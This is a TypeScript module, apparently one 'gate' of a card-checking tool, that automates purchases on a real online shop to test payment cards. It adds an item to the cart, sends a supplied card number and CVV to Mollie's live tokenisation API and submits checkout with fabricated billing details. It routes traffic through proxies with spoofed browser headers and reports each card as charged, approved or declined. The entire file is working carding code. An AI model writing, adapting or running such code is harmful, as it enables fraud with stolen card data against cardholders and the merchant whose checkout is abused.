import { load } from "cheerio";
import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/mollie/responses";

const baseUrl = "https://makesomenoisekids.com";
const productUrl = `${baseUrl}/product/very-merry-christmas-leadsheet/`;
const checkoutUrl = `${baseUrl}/checkout/`;
const productId = "19674";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36";

type CookieJar = Map<string, string>;

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (!pair) continue;
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    const name = pair.slice(0, eq);
    const cookieValue = pair.slice(eq + 1);
    if (!cookieValue || cookieValue === "deleted") {
      jar.delete(name);
      continue;
    }
    jar.set(name, cookieValue);
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
}

function browserHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "user-agent": userAgent,
    ...extra,
  };
}

function tokenisationAgent(): string {
  const payload = {
    product: "Components1.0",
    productVersion: null,
    productLocation: "card",
    parentUri: baseUrl,
    sourceUri: null,
    plugin: null,
    pluginVersion: null,
  };
  return Buffer.from(JSON.stringify(payload)).toString("base64");
}

type CheckoutData = {
  readonly nonce?: string;
  readonly profileToken?: string;
  readonly fields: Record<string, string>;
};

function parseCheckout(html: string): CheckoutData {
  const $ = load(html);
  const fields: Record<string, string> = {};
  $("input[name], select[name], textarea[name]").each((_, el) => {
    const name = $(el).attr("name");
    if (!name) return;
    const type = ($(el).attr("type") ?? "").toLowerCase();
    if (type === "checkbox" || type === "radio") {
      if ($(el).attr("checked") !== undefined) fields[name] = $(el).val() as string;
      return;
    }
    const value = $(el).val();
    if (typeof value === "string") fields[name] = value;
  });
  const nonceValue = $('input[name="woocommerce-process-checkout-nonce"]').val();
  const nonce =
    typeof nonceValue === "string" && nonceValue
      ? nonceValue
      : html.match(/woocommerce-process-checkout-nonce["']?\s*[:=]\s*["']([a-zA-Z0-9]+)["']/)?.[1];
  const profileToken =
    html.match(/profileToken["']?\s*[:=]\s*["'](pfl_[a-zA-Z0-9]+)["']/)?.[1] ??
    html.match(/(pfl_[a-zA-Z0-9]+)/)?.[1];
  return { nonce, profileToken, fields };
}

let cachedProfileToken: string | undefined;

export const gate: GateModule = {
  command: "mlc",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const jar: CookieJar = new Map();
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const form = new FormData();
      form.append("quantity", "1");
      form.append("add-to-cart", productId);
      form.append("action", "xoo_wsc_add_to_cart");

      const addResponse = await proxiedFetch(`${baseUrl}/?wc-ajax=xoo_wsc_add_to_cart`, {
        method: "POST",
        headers: browserHeaders({
          accept: "*/*",
          origin: baseUrl,
          referer: productUrl,
          "x-requested-with": "XMLHttpRequest",
        }),
        body: form,
        redirect: "follow",
      });
      mergeCookies(jar, addResponse.headers);
      await addResponse.text();
      if (addResponse.status >= 400) {
        return responses.error("Add to cart failed");
      }

      const expiry = `${String(card.month).padStart(2, "0")}/${String(card.year).slice(-2)}`;
      const tokenise = (profileToken: string) =>
        proxiedFetch("https://api.cc.mollie.com/v1/card-tokens", {
          method: "POST",
          headers: {
            accept: "*/*",
            "accept-language": "en-US,en;q=0.9",
            "cache-control": "no-cache",
            "content-type": "application/json",
            origin: "https://js.mollie.com",
            pragma: "no-cache",
            referer: "https://js.mollie.com/",
            "sec-ch-ua": '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
            "tokenisation-agent": tokenisationAgent(),
            "user-agent": userAgent,
          },
          body: JSON.stringify({
            cardHolder: "NRJ EJJ",
            cardNumber: card.number,
            cardCvv: card.cvv,
            cardExpiryDate: expiry,
            testmode: false,
            profileToken,
            hostname: "makesomenoisekids.com",
          }),
        });

      const checkoutPromise = proxiedFetch(checkoutUrl, {
        headers: browserHeaders({
          referer: productUrl,
          cookie: cookieHeader(jar),
          "upgrade-insecure-requests": "1",
        }),
        redirect: "follow",
      });
      const tokenPromise = cachedProfileToken ? tokenise(cachedProfileToken) : undefined;

      const checkoutResponse = await checkoutPromise;
      mergeCookies(jar, checkoutResponse.headers);
      const checkoutHtml = await checkoutResponse.text();
      if (checkoutResponse.status >= 400) {
        return responses.error("Checkout page unavailable");
      }

      const checkout = parseCheckout(checkoutHtml);
      const nonce = checkout.nonce;
      if (!nonce) {
        return responses.error("Checkout nonce not found");
      }

      const profileToken = checkout.profileToken ?? cachedProfileToken;
      if (!profileToken) {
        return responses.error("Mollie profile token not found");
      }
      cachedProfileToken = profileToken;

      const tokenResponse = tokenPromise ? await tokenPromise : await tokenise(profileToken);

      const tokenText = await tokenResponse.text();
      let tokenPayload: unknown;
      try {
        tokenPayload = JSON.parse(tokenText) as unknown;
      } catch {
        return responses.error("Invalid token response");
      }

      const cardToken =
        tokenPayload && typeof tokenPayload === "object"
          ? (tokenPayload as Record<string, unknown>).cardToken
          : undefined;
      if (typeof cardToken !== "string" || !cardToken) {
        return classifyPayload(tokenPayload);
      }

      const body = new URLSearchParams();
      for (const [key, value] of Object.entries(checkout.fields)) {
        if (
          key === "woocommerce-process-checkout-nonce" ||
          key === "payment_method" ||
          key === "cardToken" ||
          key === "billing_first_name" ||
          key === "billing_last_name" ||
          key === "billing_email" ||
          key === "billing_phone" ||
          key === "billing_country" ||
          key === "billing_address_1" ||
          key === "billing_city" ||
          key === "billing_postcode" ||
          key === "billing_state"
        ) {
          continue;
        }
        body.set(key, value);
      }
      body.set("billing_first_name", "royo");
      body.set("billing_last_name", "almo");
      body.set("billing_phone", "+16000890771");
      body.set("billing_email", "darkcheck@indigobook.com");
      body.set("billing_country", "US");
      body.set("billing_address_1", "123 Main St");
      body.set("billing_city", "New York");
      body.set("billing_postcode", "10001");
      body.set("billing_state", "NY");
      body.set("lang", "en");
      body.set("payment_method", "mollie_wc_gateway_creditcard");
      body.set("cardToken", cardToken);
      body.set("woocommerce-process-checkout-nonce", nonce);
      body.set("_wp_http_referer", "/?wc-ajax=update_order_review");

      const checkoutPost = await proxiedFetch(`${baseUrl}/?wc-ajax=checkout`, {
        method: "POST",
        headers: browserHeaders({
          accept: "application/json, text/javascript, */*; q=0.01",
          "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
          origin: baseUrl,
          referer: checkoutUrl,
          "x-requested-with": "XMLHttpRequest",
          cookie: cookieHeader(jar),
        }),
        body: body.toString(),
        redirect: "follow",
      });
      mergeCookies(jar, checkoutPost.headers);
      const checkoutText = await checkoutPost.text();

      let checkoutPayload: unknown;
      try {
        checkoutPayload = JSON.parse(checkoutText) as unknown;
      } catch {
        return responses.error("Invalid checkout response");
      }

      if (checkoutPayload && typeof checkoutPayload === "object") {
        const record = checkoutPayload as Record<string, unknown>;
        if (record.result === "success") {
          const redirect = typeof record.redirect === "string" ? record.redirect : "";
          if (
            redirect.includes("pay.mollie.nl") ||
            redirect.includes("prepare-authentication") ||
            redirect.includes("authenticate")
          ) {
            return responses.approved("Authentication Required");
          }
          return responses.charged();
        }
        return classifyPayload(record.messages ?? record);
      }

      return responses.error("Invalid checkout response");
    } catch {
      return responses.error("Gate request failed");
    }
  },
};
